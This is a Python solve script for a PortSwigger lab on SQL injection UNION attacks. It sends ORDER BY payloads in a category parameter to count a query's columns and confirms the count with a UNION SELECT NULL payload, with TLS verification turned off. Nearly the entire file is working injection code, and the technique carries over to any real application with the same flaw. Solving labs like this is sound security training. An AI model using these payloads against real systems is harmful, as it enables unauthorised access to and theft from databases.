#!/usr/bin/env python3
"""
Solve script for PortSwigger Lab: SQL injection UNION attack, determining the number of columns.
Probes with ORDER BY then confirms with UNION SELECT NULL.
"""

import argparse
import requests
import urllib3

urllib3.disable_warnings()


def find_num_columns(lab_host: str) -> int:
    for n in range(1, 20):
        payload = f"' ORDER BY {n}--"
        resp = requests.get(f"https://{lab_host}/filter", params={"category": payload}, verify=False)
        if resp.status_code == 500 or "error" in resp.text.lower():
            return n - 1
    return -1


def confirm_and_solve(lab_host: str, num_cols: int) -> bool:
    nulls = ",".join(["NULL"] * num_cols)
    payload = f"' UNION SELECT {nulls}--"
    resp = requests.get(f"https://{lab_host}/filter", params={"category": payload}, verify=False)
    return resp.status_code == 200


def main():
    parser = argparse.ArgumentParser(description="SQLi UNION attack — determine number of columns")
    parser.add_argument("lab_host", help="Lab hostname (e.g. LAB-ID.web-security-academy.net)")
    args = parser.parse_args()

    n = find_num_columns(args.lab_host)
    print(f"[+] Number of columns: {n}")
    if confirm_and_solve(args.lab_host, n):
        print("[+] UNION SELECT NULL confirmed — lab solved.")


if __name__ == "__main__":
    main()
